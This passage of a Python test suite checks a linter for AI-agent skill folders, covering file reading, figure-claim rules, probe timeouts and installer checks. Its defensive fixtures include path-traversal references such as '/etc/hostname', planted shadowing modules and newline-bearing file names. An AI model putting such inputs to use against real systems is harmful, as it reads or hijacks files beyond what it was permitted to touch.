                self.assertEqual([f["line"] for f in report["findings"] if f["id"] == "SBC-02"],
                                 [lines.index("Zylos says so.") + 1])
                self.assertEqual([f["line"] for f in report["findings"] if f["id"] == "SBC-04"],
                                 [lines.index(TOKEN_CLAIM) + 1])

    def test_windows_line_ends_keep_the_line_numbers(self):
        md = GOOD_SKILL_MD + "\nZylos says so.\n"
        fx = Fixture(self, skill_md=md.replace("\n", "\r\n"), yaml=GOOD_YAML.replace("\n", "\r\n"))
        _proc, report = fx.check("--no-run")
        self.assertEqual([(f["id"], f["line"]) for f in report["findings"]],
                         [("SBC-02", md.split("\n").index("Zylos says so.") + 1)])


class NothingIsSkippedSilentlyTest(unittest.TestCase):
    def test_linked_folder_is_reported_and_not_followed(self):
        for named in (False, True):
            with self.subTest(named_in_the_docs=named):
                md = GOOD_SKILL_MD
                if named:
                    md = with_line(md, "Copy `${CLAUDE_SKILL_DIR}/references/more/` to start.")
                fx = Fixture(self, skill_md=md, extra={"outside/notes.md": "Zylos says so.\n"})
                make_link(self, os.path.join(fx.root, "outside"),
                          os.path.join(fx.skill_dir, "references", "more"), True)
                _proc, report = fx.check("--no-run")
                self.assertTrue([f for f in report["findings"] if f["severity"] == "FAIL"
                                 and "link" in f["message"] and f["file"].endswith("references/more")],
                                report["findings"])
                self.assertEqual([f for f in report["findings"] if f["id"] == "SBC-02"
                                  and "Zylos" in f["evidence"]], [])

    def test_folder_that_is_never_read_is_named(self):
        for name in ("node_modules", ".git", "__pycache__"):
            with self.subTest(folder=name):
                fx = Fixture(self, extra={"demo-skill/%s/notes.md" % name: "Zylos says so.\n"})
                proc, report = fx.check("--no-run")
                checks = {c["id"]: c for c in report["checks"]}
                self.assertEqual(report["findings"], [])
                self.assertEqual(checks["SBC-02"]["status"], "SKIP")
                self.assertTrue(any(name in note for note in checks["SBC-02"]["notes"]), checks["SBC-02"])
                self.assertEqual(proc.returncode, 0)
                proc, _report = fx.check("--no-run", "--strict")
                self.assertEqual(proc.returncode, 1)

    def test_text_with_a_bad_byte_late_in_the_file_is_reported(self):
        for name in ("notes.adoc", "notes.weird", "NOTES"):
            with self.subTest(file=name):
                fx = Fixture(self)
                write_bytes(fx, "demo-skill/references/" + name, b"plain text line\n" * 600 + b"caf\xe9 Zylos\n")
                _proc, report = fx.check("--no-run")
                self.assertTrue([f for f in report["findings"] if f["severity"] == "FAIL"
                                 and f["file"].endswith(name) and "not UTF-8" in f["message"]],
                                report["findings"])

    def test_utf16_text_is_reported(self):
        for name in ("notes.weird", "notes.md"):
            with self.subTest(file=name):
                fx = Fixture(self)
                write_bytes(fx, "demo-skill/references/" + name, "Zylos says so.\n".encode("utf-16"))
                _proc, report = fx.check("--no-run")
                self.assertTrue([f for f in report["findings"] if f["severity"] == "FAIL"
                                 and f["file"].endswith(name) and "not UTF-8" in f["message"]],
                                report["findings"])

    def test_one_stray_nul_byte_does_not_hide_a_text_file(self):
        fx = Fixture(self)
        write_bytes(fx, "demo-skill/references/notes.weird", b"Zylos says so.\x00\n" + b"plain text\n" * 50)
        _proc, report = fx.check("--no-run", "--only", "SBC-02")
        self.assertEqual([f["file"] for f in report["findings"]], ["demo-skill/references/notes.weird"])

    def test_folder_that_cannot_be_listed_is_reported(self):
        checker = load_checker()
        problems = []
        missing = os.path.join(tempfile.gettempdir(), "sbc-no-such-folder-%d" % os.getpid())
        self.assertEqual(checker.walk_files(missing, None, problems), [])
        self.assertEqual([problem for _path, problem in problems], ["unreadable-folder"])
        self.assertIn("unreadable-folder", checker.UNREAD)

    def test_file_name_with_a_control_character_stays_on_one_line(self):
        fx = Fixture(self)
        try:
            fx.write("demo-skill/references/bad\nname.md", "Zylos says so.\n")
        except (OSError, ValueError):
            self.skipTest("this disk cannot hold a newline in a file name")
        proc = run_check(fx.skill_dir, "--repo", fx.root, "--no-run")
        for line in proc.stdout.decode("utf-8").splitlines():
            self.assertRegex(line, r"^(?:FAIL|WARN|SKIP|PASS)  SBC-\d\d  |^demo-skill: ")
        _proc, report = fx.check("--no-run")
        self.assertTrue(report["findings"])
        for finding in report["findings"]:
            self.assertNotIn("\n", finding["file"])

    def test_suffix_is_matched_in_any_letter_case(self):
        fx = Fixture(self, extra={"demo-skill/references/NOTES.MD": TOKEN_CLAIM + "\n"})
        _proc, report = fx.check("--no-run")
        self.assertEqual([(f["id"], f["file"]) for f in report["findings"]],
                         [("SBC-04", "demo-skill/references/NOTES.MD")])

    def test_byte_order_mark_is_reported_once_under_structure(self):
        fx = Fixture(self, extra={"demo-skill/references/notes.md": "\ufeffHello.\n"})
        _proc, report = fx.check("--no-run")
        self.assertEqual([f["id"] for f in report["findings"] if "byte-order mark" in f["message"]], ["SBC-01"])
        _proc, report = fx.check("--no-run", "--only", "SBC-02")
        self.assertEqual(report["findings"], [])

    def test_unread_file_fails_the_figure_check_when_structure_is_not_run(self):
        fx = Fixture(self)
        write_bytes(fx, "demo-skill/references/notes.md", b"caf\xe9\n")
        proc, report = fx.check("--no-run", "--only", "SBC-02")
        self.assertEqual(ids(report, "FAIL"), ["SBC-02"])
        self.assertEqual(proc.returncode, 1)

    def test_only_limits_the_checks_and_the_findings(self):
        md = with_line(with_line(GOOD_SKILL_MD, "Zylos says so."), TOKEN_CLAIM)
        _proc, report = Fixture(self, skill_md=md).check("--no-run", "--only", "SBC-02")
        self.assertEqual(ids(report), ["SBC-02"])
        self.assertEqual([c["id"] for c in report["checks"]], ["SBC-02"])


class LabelChecksReadEveryProseFileTest(unittest.TestCase):
    def test_unlabelled_token_figure_in_any_prose_file_fails(self):
        for rel in ("references/notes.markdown", "references/notes.mdx", "references/notes.rst",
                    "references/notes.adoc", "assets/page.html", "references/NOTES", "references/notes.txt"):
            with self.subTest(file=rel):
                fx = Fixture(self, extra={"demo-skill/" + rel: TOKEN_CLAIM + "\n"})
                _proc, report = fx.check("--no-run", "--only", "SBC-04")
                self.assertEqual([f["file"] for f in report["findings"]], ["demo-skill/" + rel])

    def test_weak_marker_does_not_excuse_a_saving(self):
        lines = {
            "At the default setting this trick saves 40% of tokens.": "FAIL",
            "Within the token budget, the trick cuts 40% of tokens.": "FAIL",
            "Keep the tool budget under 10% of the context; more is waste.": None,
            "The model scored 91% on the benchmark.": "WARN",
        }
        body = "# Notes\n\n" + "\n\n".join(lines) + "\n"
        fx = Fixture(self, extra={"demo-skill/references/notes.md": body})
        _proc, report = fx.check("--no-run", "--only", "SBC-04")
        text = body.split("\n")
        got = {text[f["line"] - 1]: f["severity"] for f in report["findings"]}
        self.assertEqual(got, {line: severity for line, severity in lines.items() if severity})


class SlowInputTest(unittest.TestCase):
    def test_hostile_text_is_checked_in_bounded_time(self):
        import contextlib
        import io
        import time
        checker = load_checker()
        extra = {
            "demo-skill/references/blank.md": "7" + "\n" * 30000 + "end\n",
            "demo-skill/references/not.md": "not " * 37500 + ". Paste the full log here.\n",
            "demo-skill/references/adobe.md": "# " + "adobe " * 6000 + "\n",
            "demo-skill/references/commas.md": "1," * 30000 + " to 5 tokens\n",
            "demo-skill/references/independent.md": "independent " * 12000 + "40% fewer tokens\n",
        }
        fx = Fixture(self, extra=extra)
        out = io.StringIO()
        start = time.monotonic()
        with contextlib.redirect_stdout(out):
            rc = checker.main([fx.skill_dir, "--repo", fx.root, "--no-run", "--json"])
        self.assertLess(time.monotonic() - start, 20)
        self.assertIn(rc, (0, 1), out.getvalue())

    def test_number_too_long_to_convert_is_not_a_crash(self):
        md = with_line(GOOD_SKILL_MD, "The run used " + "9" * 400 + "k tokens and this file stays under "
                       + "9" * 5000 + " tokens.")
        proc, _report = Fixture(self, skill_md=md).check("--no-run")
        self.assertIn(proc.returncode, (0, 1), text_of(proc))
        self.assertNotIn("internal error", text_of(proc))

    def test_one_skill_that_breaks_the_checker_does_not_hide_the_others(self):
        import contextlib
        import io
        checker = load_checker()
        other_md = GOOD_SKILL_MD.replace("demo-skill", "other-skill") + "\nZylos says so.\n"
        fx = Fixture(self, extra={"other-skill/SKILL.md": other_md,
                                  "other-skill/skill.yaml": GOOD_YAML.replace("demo-skill", "other-skill")})
        original = checker.check_structure

        def boom(skill, report):
            if skill.name == "demo-skill":
                raise RuntimeError("boom")
            return original(skill, report)
        checker.check_structure = boom
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            code = checker.main(["--repo", fx.root, "--all", "--no-run", "--json"])
        report = json.loads(out.getvalue())
        self.assertEqual(code, 1)
        self.assertTrue([f for f in report["findings"] if f["severity"] == "FAIL"
                         and "internal error" in f["message"] and f["file"].startswith("demo-skill")],
                        report["findings"])
        self.assertTrue([f for f in report["findings"] if f["id"] == "SBC-02"
                         and f["file"].startswith("other-skill")], report["findings"])

    def test_many_findings_in_one_file_are_counted_not_listed(self):
        body = "".join("Line %d: this trick saves 4%d%% of tokens.\n\n" % (i, i % 10) for i in range(400))
        fx = Fixture(self, extra={"demo-skill/references/notes.md": body})
        _proc, report = fx.check("--no-run", "--only", "SBC-04")
        self.assertLess(len(report["findings"]), 80)
        self.assertTrue([f for f in report["findings"] if "more" in f["message"]
                         and "not listed" in f["message"]], report["findings"][-3:])


class OwnSourceTest(unittest.TestCase):
    def test_checker_and_test_source_hold_no_invisible_character(self):
        """A zero-width or separator character belongs in the source as an escape: a literal one cannot
        be seen in review, and an outside security gate reads it as hidden text."""
        for path in (SCRIPT, __file__):
            with open(path, encoding="utf-8") as handle:
                lines = handle.read().split("\n")
            found = [(number, "U+%04X" % ord(char)) for number, line in enumerate(lines, 1) for char in line
                     if unicodedata.category(char) in ("Cf", "Cc", "Zl", "Zp") and char != "\t"
                     or unicodedata.category(char) == "Zs" and char != " "]
            self.assertEqual([], found, os.path.basename(path))


class OwnImportsTest(unittest.TestCase):
    def test_a_module_planted_beside_the_checker_is_not_imported(self):
        folder = tempfile.mkdtemp(prefix="sbc_copy_")
        self.addCleanup(shutil.rmtree, folder, True)
        shutil.copy(SCRIPT, folder)
        for name in ("tempfile", "argparse", "shutil", "ast", "json", "stat", "subprocess", "unicodedata",
                     "bisect", "__future__"):
            with open(os.path.join(folder, name + ".py"), "w", encoding="utf-8") as handle:
                handle.write('print("PLANTED %s")\nraise SystemExit(7)\n' % name)
        env = {k: v for k, v in os.environ.items() if k != "PYTHONSAFEPATH"}
        env["PYTHONDONTWRITEBYTECODE"] = "1"
        proc = subprocess.run([sys.executable, os.path.join(folder, "skill-build-check.py"), "--self-test"],
                              capture_output=True, env=env, timeout=120)
        self.assertNotIn("PLANTED", text_of(proc))
        self.assertEqual(proc.returncode, 0, text_of(proc))

    def test_a_path_that_leaves_the_skill_folder_is_refused(self):
        for ref in ("../canary/notes.md", "references/../../canary/notes.md", "/etc/hostname"):
            with self.subTest(ref=ref):
                md = with_line(GOOD_SKILL_MD, "Read `${CLAUDE_SKILL_DIR}/%s` first." % ref)
                fx = Fixture(self, skill_md=md, extra={"canary/notes.md": "Zylos says so.\n"})
                _proc, report = fx.check("--no-run")
                self.assertTrue([f for f in report["findings"] if f["id"] == "SBC-06" and f["severity"] == "FAIL"
                                 and "leaves the skill folder" in f["message"]], report["findings"])
                self.assertNotIn("SBC-02", ids(report))


SELF_TEST_HANGS = swap(GOOD_SCRIPT, '        print("self-test: 2 of 2 cases passed")\n',
                       "        import time\n        time.sleep(600)\n")
SELF_TEST_FAILS = swap(GOOD_SCRIPT, '        print("self-test: 2 of 2 cases passed")\n        return 0',
                       '        print("self-test: 1 of 2 cases passed")\n        return 1')
ALWAYS_HANGS = swap(GOOD_SCRIPT, "    parser = argparse.ArgumentParser()\n",
                    "    import time\n    time.sleep(600)\n    parser = argparse.ArgumentParser()\n")
LEAVES_A_CHILD = swap(
    GOOD_SCRIPT, "    parser = argparse.ArgumentParser()\n",
    "    import subprocess\n    import time\n"
    "    if len(sys.argv) > 1 and not sys.argv[1].startswith('--'):\n"
    "        child = subprocess.Popen([sys.executable, '-c', 'import time; time.sleep(300)'])\n"
    "        note = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'child.pid')\n"
    "        with open(note, 'w', encoding='utf-8') as handle:\n"
    "            handle.write(str(child.pid))\n"
    "        time.sleep(600)\n"
    "    parser = argparse.ArgumentParser()\n")
READS_STDIN = swap(GOOD_SCRIPT, "    parser = argparse.ArgumentParser()\n",
                   "    sys.stdin.read()\n    parser = argparse.ArgumentParser()\n")


def many_passes(count):
    return swap(GOOD_SCRIPT, '        print("self-test: 2 of 2 cases passed")\n',
                "        for number in range(%d):\n            print('PASS  case %%d' %% number)\n"
                '        print("self-test: 2 of 2 cases passed")\n' % count)


def process_is_gone(pid):
    try:
        os.kill(pid, 0)
    except OSError:
        return True
    try:
        with open("/proc/%d/stat" % pid, encoding="utf-8") as handle:
            return handle.read().rsplit(")", 1)[-1].split()[0] == "Z"
    except OSError:
        return False


class ProbeReviewTest(unittest.TestCase):
    def test_self_test_that_hangs_fails(self):
        fx = Fixture(self, script=SELF_TEST_HANGS)
        _proc, report = fx.check("--probe-timeout", "1")
        hung = [f for f in report["findings"] if "--self-test" in f["message"] and "did not finish" in f["message"]]
        self.assertTrue(hung, report["findings"])
        self.assertIn("FAIL", {f["severity"] for f in hung})

    def test_self_test_that_fails_fails_the_gate_check(self):
        fx = Fixture(self, script=SELF_TEST_FAILS)
        _proc, report = fx.check()
        self.assertTrue([f for f in report["findings"] if f["id"] == "SBC-07" and f["severity"] == "FAIL"
                         and "--self-test" in f["message"]], report["findings"])

    def test_script_that_always_hangs_is_not_started_again_from_the_installed_copy(self):
        fx = Fixture(self, script=ALWAYS_HANGS, with_install=True)
        _proc, report = fx.check("--probe-timeout", "2")
        self.assertEqual([f for f in report["findings"] if f["id"] == "SBC-12"
                          and "installed copy" in f["message"]], [])
        notes = {c["id"]: c["notes"] for c in report["checks"]}
        self.assertTrue(any("installed copy" in note for note in notes["SBC-12"]), notes["SBC-12"])

    @unittest.skipUnless(os.name == "posix", "process groups are checked on POSIX only")
    def test_child_of_a_stopped_script_is_stopped_too(self):
        import time
        fx = Fixture(self, script=LEAVES_A_CHILD)
        fx.check("--probe-timeout", "2")
        note = os.path.join(fx.root, "scripts", "child.pid")
        self.assertTrue(os.path.isfile(note), "the script never started its child")
        with open(note, encoding="utf-8") as handle:
            pid = int(handle.read())
        deadline = time.monotonic() + 5
        while not process_is_gone(pid) and time.monotonic() < deadline:
            time.sleep(0.1)
        gone = process_is_gone(pid)
        if not gone:
            os.kill(pid, 9)
        self.assertTrue(gone, "the child of a stopped script was left running")

    def test_probed_script_does_not_read_the_callers_stdin(self):
        fx = Fixture(self, script=READS_STDIN)
        env = dict(os.environ)
        env["PYTHONDONTWRITEBYTECODE"] = "1"
        proc = subprocess.Popen([sys.executable, SCRIPT, fx.skill_dir, "--repo", fx.root, "--json",
                                 "--probe-timeout", "3"], stdin=subprocess.PIPE, stdout=subprocess.PIPE,
                                stderr=subprocess.DEVNULL, env=env)
        try:
            out = proc.stdout.read()
        finally:
            proc.stdin.close()
            proc.stdout.close()
            proc.wait()
        report = json.loads(out.decode("utf-8"))
        self.assertEqual([f for f in report["findings"] if "did not finish" in f["message"]], [])

    def test_probe_folder_is_removed(self):
        fx = Fixture(self)
        private = tempfile.mkdtemp(prefix="sbc_tmp_")
        self.addCleanup(shutil.rmtree, private, True)
        proc = run_check(fx.skill_dir, "--repo", fx.root, "--json",
                         env_extra={"TMPDIR": private, "TEMP": private, "TMP": private})
        self.assertEqual(proc.returncode, 0, text_of(proc))
        self.assertEqual(os.listdir(private), [])

    def test_ten_passing_lines_warn_and_nine_do_not(self):
        for count, warns in ((9, False), (10, True)):
            with self.subTest(lines=count):
                _proc, report = Fixture(self, script=many_passes(count)).check()
                found = [f for f in report["findings"] if f["id"] == "SBC-13" and "passing lines" in f["message"]]
                self.assertEqual(bool(found), warns, report["findings"])

    def test_fenced_example_is_not_linted_for_token_rules(self):
        md = GOOD_SKILL_MD + "\n```\nPaste the full log into the chat.\n```\n"
        _proc, report = Fixture(self, skill_md=md).check("--no-run")
        self.assertNotIn("SBC-13", ids(report))
        md = with_line(GOOD_SKILL_MD, "Paste the full log into the chat.")
        _proc, report = Fixture(self, skill_md=md).check("--no-run")
        self.assertIn("SBC-13", ids(report, "WARN"))

    def test_unicode_error_text_without_a_traceback_fails(self):
        script = swap(GOOD_SCRIPT, UNREADABLE,
                      '    except UnicodeDecodeError:\n        print("UnicodeDecodeError: bad bytes")\n'
                      "        return 2\n" + UNREADABLE)
        _proc, report = Fixture(self, script=script).check()
        self.assertTrue([f for f in report["findings"] if f["id"] == "SBC-08" and "Unicode error" in f["message"]],
                        report["findings"])


class CommandLineSecondReviewTest(unittest.TestCase):
    def test_all_with_a_skill_folder_is_a_usage_error(self):
        fx = Fixture(self)
        proc = run_check(fx.skill_dir, "--repo", fx.root, "--all", "--no-run")
        self.assertEqual(proc.returncode, 2, text_of(proc))

    def test_bad_option_values_are_usage_errors(self):
        fx = Fixture(self)
        for args in (["--base=-x"], ["--probe-timeout", "0"], ["--probe-timeout", "99999"],
                     ["--output", "listing.md"]):
            with self.subTest(args=args):
                proc = run_check(fx.skill_dir, "--repo", fx.root, "--no-run", *args, cwd=fx.root)
                self.assertEqual(proc.returncode, 2, text_of(proc))
        self.assertFalse(os.path.exists(os.path.join(fx.root, "listing.md")))

    def test_check_ids_are_read_in_any_letter_case(self):
        fx = Fixture(self, skill_md=with_line(GOOD_SKILL_MD, "Zylos says so."))
        proc, report = fx.check("--no-run", "--only", "sbc-02")
        self.assertEqual(proc.returncode, 1, text_of(proc))
        self.assertEqual([c["id"] for c in report["checks"]], ["SBC-02"])

    def test_failing_self_test_exits_1(self):
        import contextlib
        import io
        checker = load_checker()
        checker.scan_forbidden = lambda *_args, **_kwargs: []
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            code = checker.self_test()
        self.assertEqual(code, 1)
        self.assertIn("FAIL  self-test case", out.getvalue())

    def test_non_ascii_evidence_prints_on_a_cp1252_console(self):
        fx = Fixture(self, skill_md=with_line(GOOD_SKILL_MD, "Zylos — اختبار says so."))
        proc = run_check(fx.skill_dir, "--repo", fx.root, "--no-run", "--verbose",
                         env_extra={"PYTHONIOENCODING": "cp1252", "PYTHONUTF8": "0"})
        self.assertEqual(proc.returncode, 1, text_of(proc))
        self.assertNotIn("internal error", text_of(proc))
        self.assertIn(b"Zylos", proc.stdout)


class FigureRulePinsTest(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.checker = load_checker()

    def found(self, text):
        return {fid for _line, fid in self.checker.scan_forbidden(text, True)}

    def test_rule_details(self):
        caught = [
            ("F03", "Elastic measured a 63.60% token cut."),
            ("F03", "Elastic measured a 63.6％ token cut."),
            ("F06", "There is a 70x gap between the two setups."),
            ("F15", "Nadir block masking saves 1,100 EUR a month."),
        ]
        for fid, text in caught:
            with self.subTest(text=text):
                self.assertIn(fid, self.found(text))
        for text in ("The MCP server used 27,000 tokens in the run.",
                     "## A\n\n### Elastic\n\nIntro.\n\n## B\n\nThe cut was 63.6 in the end.\n"):
            with self.subTest(text=text):
                self.assertEqual(self.found(text), set())

    def test_hit_line_is_the_line_of_the_digit(self):
        text = "MCP is\nfour times the token cost of the CLI.\n"
        self.assertEqual(self.checker.scan_forbidden(text, True), [(2, "F01")])

    def test_number_word_over_two_lines_keeps_later_line_numbers(self):
        text = "OpenClaw sends twenty\nsix thousand tokens up front.\n\nZylos says so.\n"
        self.assertIn((4, "F09"), self.checker.scan_forbidden(text, True))

    def test_restricted_rule_details(self):
        def missing(rule, line):
            return [hit for hit in self.checker.restricted_hits(line) if hit[0] == rule and hit[2]]
        self.assertTrue(missing("R13", "Observation masking cut agent costs by 50%."))
        self.assertTrue(missing("R13", "Observation masking cut agent costs by 53% (JetBrains, not independent)."))
        self.assertFalse(missing("R13", "Observation masking cut agent costs by 53% (JetBrains, independent)."))


CARELESS_INSTALLER = '''"""An installer that copies the whole skill folder, bytecode and all."""
import argparse
import os
import shutil
import sys


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--target", required=True)
    parser.add_argument("--skills", required=True)
    args = parser.parse_args()
    here = os.path.dirname(os.path.abspath(__file__))
    shutil.copytree(os.path.join(here, args.skills), os.path.join(args.target, args.skills))
    return 0


if __name__ == "__main__":
    sys.exit(main())
'''


class SmallBehaviourPinsTest(unittest.TestCase):
    def test_arxiv_pdf_link_is_read_as_a_citation(self):
        fx = Fixture(self, skill_md=with_line(GOOD_SKILL_MD, "See https://arxiv.org/pdf/2502.18600 for it."))
        _proc, report = fx.check("--no-run")
        self.assertIn("SBC-05", ids(report, "FAIL"))

    def test_arxiv_entry_that_names_another_skill_warns(self):
        sources = GOOD_SOURCES + "\n- **A paper**, arXiv:2502.18600. Cited in: `other-skill`.\n"
        fx = Fixture(self, sources=sources, skill_md=with_line(GOOD_SKILL_MD, "See arXiv:2502.18600 for it."))
        _proc, report = fx.check("--no-run")
        self.assertIn("SBC-05", ids(report, "WARN"))
        self.assertNotIn("SBC-05", ids(report, "FAIL"))

    def test_size_claim_is_held_against_characters_over_four(self):
        md = with_line(GOOD_SKILL_MD, "This file stays under 80 tokens.")
        self.assertTrue(len(md) // 8 < 80 < len(md) // 4)
        _proc, report = Fixture(self, skill_md=md).check("--no-run")
        self.assertTrue([f for f in report["findings"] if f["id"] == "SBC-05" and "claims under" in f["message"]])

    def test_full_stop_after_a_path_is_not_part_of_the_path(self):
        md = with_line(GOOD_SKILL_MD, "The notes are in ${CLAUDE_SKILL_DIR}/references/notes.md.")
        fx = Fixture(self, skill_md=md, extra={"demo-skill/references/notes.md": "Hello.\n"})
        _proc, report = fx.check("--no-run")
        self.assertNotIn("SBC-06", ids(report))

    def test_unix_only_import_and_null_device_fail(self):
        for change in ("import sys\nimport termios\n", 'import sys\nSINK = "/dev/null"\n'):
            with self.subTest(change=change):
                fx = Fixture(self, script=swap(GOOD_SCRIPT, "import sys\n", change))
                _proc, report = fx.check("--no-run")
                self.assertIn("SBC-09", ids(report, "FAIL"))

    def test_ruled_out_repo_is_found_in_any_letter_case(self):
        name = ("PrimeIntellect-ai/" + "prime-agent").upper()
        fx = Fixture(self, skill_md=with_line(GOOD_SKILL_MD, "Compare with %s." % name))
        _proc, report = fx.check("--no-run")
        self.assertIn("SBC-11", ids(report, "FAIL"))

    def test_repo_with_no_licence_and_no_code_copied_warns(self):
        sources = GOOD_SOURCES + ("\n- **acme/widget** — The repo carries no licence; no code copied, "
                                  "idea only. Cited in: `demo-skill`.\n")
        fx = Fixture(self, sources=sources,
                     skill_md=with_line(GOOD_SKILL_MD, "The idea is from https://github.com/acme/widget."))
        _proc, report = fx.check("--no-run")
        self.assertIn("SBC-11", ids(report, "WARN"))
        self.assertNotIn("SBC-11", ids(report, "FAIL"))

    def test_git_suffix_on_a_repo_link_is_dropped(self):
        sources = GOOD_SOURCES + "\n- **acme/widget** — MIT License. Cited in: `demo-skill`.\n"
        fx = Fixture(self, sources=sources,
                     skill_md=with_line(GOOD_SKILL_MD, "Clone https://github.com/acme/widget.git to read it."))
        _proc, report = fx.check("--no-run")
        self.assertNotIn("SBC-11", ids(report))

    def test_bytecode_folder_copied_by_the_installer_fails(self):
        # The repo's install.py never copies __pycache__, so the fixture brings a careless installer.
        fx = Fixture(self, extra={"demo-skill/__pycache__/x.cpython-313.pyc": "x",
                                  "install.py": CARELESS_INSTALLER})
        _proc, report = fx.check()
        self.assertTrue([f for f in report["findings"] if f["id"] == "SBC-12" and "__pycache__" in f["message"]],
                        report["findings"])

    def test_file_named_only_in_yaml_is_missing_from_the_install(self):
        yaml = GOOD_YAML + "# see ${CLAUDE_SKILL_DIR}/scripts/extra-tool.py\n"
        fx = Fixture(self, yaml=yaml, with_install=True,
                     extra={"scripts/extra-tool.py": '"""Extra."""\n'})
        _proc, report = fx.check()
        self.assertTrue([f for f in report["findings"] if f["id"] == "SBC-12"
                         and "missing from the installed skill" in f["message"]], report["findings"])

    def test_all_reads_the_workflow_folder(self):
        fx = Fixture(self, extra={".github/workflows/ci.yml": "# Zylos says so\n"})
        proc = run_check("--repo", fx.root, "--all", "--no-run", "--only", "SBC-02", "--json")
        report = json.loads(proc.stdout.decode("utf-8"))
        self.assertEqual([f["file"] for f in report["findings"]], [".github/workflows/ci.yml"])

    def test_module_the_script_imports_is_scanned(self):
        script = swap(GOOD_SCRIPT, "import sys\n", "import sys\nimport demo_helper\n")
        fx = Fixture(self, script=script, extra={"scripts/demo_helper.py": '"""Helper."""\n# Zylos says so\n'})
        _proc, report = fx.check("--no-run", "--only", "SBC-02")
        self.assertEqual([f["file"] for f in report["findings"]], ["scripts/demo_helper.py"])


class RepoTest(unittest.TestCase):
    """The standard run on this repo itself."""

    def test_the_standards_own_skill_passes(self):
        proc = run_check(os.path.join(REPO_ROOT, SELF_SKILL), "--repo", REPO_ROOT, "--json")
        report = json.loads(proc.stdout.decode("utf-8"))
        self.assertEqual(report["findings"], [], text_of(proc))
        self.assertEqual(proc.returncode, 0)

    def test_terse_agent_chat_passes_the_figure_checks(self):
        proc = run_check(os.path.join(REPO_ROOT, "terse-agent-chat"), "--repo", REPO_ROOT,
                         "--json", "--no-run")
        report = json.loads(proc.stdout.decode("utf-8"))
        figure_ids = {"SBC-02", "SBC-03", "SBC-04", "SBC-05"}
        self.assertEqual([f for f in report["findings"] if f["id"] in figure_ids], [])

    def test_no_skill_and_no_shared_doc_holds_a_forbidden_figure(self):
        proc = run_check("--repo", REPO_ROOT, "--all", "--only", "SBC-02", "--json", "--no-run")
        report = json.loads(proc.stdout.decode("utf-8"))
        self.assertEqual(report["findings"], [], text_of(proc))
        self.assertEqual(proc.returncode, 0)
        self.assertGreaterEqual(report["skills_checked"], 34)

    def test_forbidden_list_file_is_the_checkers_own_listing(self):
        proc = run_check("--list-forbidden")
        self.assertEqual(proc.returncode, 0, text_of(proc))
        listed = proc.stdout.decode("utf-8").replace("\r\n", "\n").strip()
        with open(os.path.join(REPO_ROOT, SELF_SKILL, "references", "forbidden-figures.md"),
                  encoding="utf-8") as handle:
            on_disk = handle.read().strip()
        self.assertTrue(on_disk.endswith(listed),
                        "references/forbidden-figures.md is not the output of --list-forbidden")

    def test_source_type_findings_in_older_skills_do_not_grow(self):
        """A ratchet: the numbers may go down, never up."""
        known = KNOWN_SOURCE_TYPE_FINDINGS
        proc = run_check("--repo", REPO_ROOT, "--all", "--only", "SBC-03,SBC-04", "--json", "--no-run")
        report = json.loads(proc.stdout.decode("utf-8"))
        counts = {}
        for finding in report["findings"]:
            top = finding["file"].split("/")[0]
            counts[top] = counts.get(top, 0) + 1
        for top, count in sorted(counts.items()):
            with self.subTest(where=top):
                self.assertLessEqual(count, known.get(top, 0),
                                     "%s has more unlabelled figure lines than when 0.27.0 was cut" % top)


# Unlabelled or mislabelled figure lines per top-level folder or file, as
# counted by `--all --only SBC-03,SBC-04`. 0.27.0 was cut with 35; each of
# them now names its source type, so no folder is allowed any.
KNOWN_SOURCE_TYPE_FINDINGS = {}


# The source type decided for each of the 35 lines 0.27.0 left unlabelled:
# (file, words that find the line, source type the line must name).
DECIDED_SOURCE_TYPES = [
    ("SOURCES.md", "beats GRPO by 6 percent", "author self-eval"),
    ("SOURCES.md", "90 percent cost cut", "vendor claim"),
    ("SOURCES.md", "more reliable", "vendor claim"),
    ("agent-harness-audit/SKILL.md", "90.6 percent", "independent"),
    ("executable-decision-graphs/SKILL.md", "The SearchQA saving is not a deployment saving", "author self-eval"),
    ("executable-decision-graphs/SKILL.md", "HumanEval, 98 tasks", "author self-eval"),
    ("executable-decision-graphs/SKILL.md", "VisualWebArena, 546 test tasks", "author self-eval"),
    ("executable-decision-graphs/SKILL.md", "- MBPP ablation", "author self-eval"),
    ("executable-decision-graphs/references/evidence.md", "The paper gives the savings as", "author self-eval"),
    ("executable-decision-graphs/references/evidence.md", "HarnessMM-V: 15.93%", "author self-eval"),
    ("executable-decision-graphs/references/evidence.md", "GDR reduces complete cost", "author self-eval"),
    ("executable-decision-graphs/references/evidence.md", "a measured 19.52% cost reduction", "author self-eval"),
    ("executable-decision-graphs/references/evidence.md", "a 76.19% cost reduction", "author self-eval"),
    ("executable-decision-graphs/references/evidence.md", "interval for the correctness difference", "author self-eval"),
    ("executable-decision-graphs/references/evidence.md", "On complete SearchQA validation", "author self-eval"),
    ("executable-decision-graphs/references/evidence.md", "The split: Figure 2's caption", "author self-eval"),
    ("executable-decision-graphs/references/evidence.md", "as a deployment saving", "author self-eval"),
    ("executable-decision-graphs/references/evidence.md", "The README's web-tasks table", "author self-eval"),
    ("prompt-compilation-and-post-training/references/evidence.md", "across six tasks GEPA beats", "author self-eval"),
    ("prompt-compilation-and-post-training/references/evidence.md", "DSPy documentation, Shopify report", "vendor claim"),
    ("rag-patterns/references/structured-retrieval.md", "Treat STAIR's hallucination figure", "author self-eval"),
    ("rag-patterns/references/structured-retrieval.md", "Treat STAIR's Recall at 1 figure", "author self-eval"),
    ("token-economics-and-caching/references/pricing.md", "Checked against the claude-api skill", "provider pricing"),
    ("unhobbling-agent-harnesses/SKILL.md", "Its Figure 1:", "provider self-eval"),
    ("unhobbling-agent-harnesses/SKILL.md", "1. Verification rituals.", "provider self-eval"),
    ("unhobbling-agent-harnesses/SKILL.md", "2. Redundant review steps.", "provider self-eval"),
    ("unhobbling-agent-harnesses/SKILL.md", "4. Fixed process guidance.", "provider self-eval"),
    ("unhobbling-agent-harnesses/SKILL.md", "6. Mis-calibrated sub-agents.", "provider self-eval"),
    ("unhobbling-agent-harnesses/SKILL.md", "9. Boosters.", "provider self-eval"),
    ("unhobbling-agent-harnesses/references/evidence.md", "| Verification rituals |", "provider self-eval"),
    ("unhobbling-agent-harnesses/references/evidence.md", "| Redundant review steps |", "provider self-eval"),
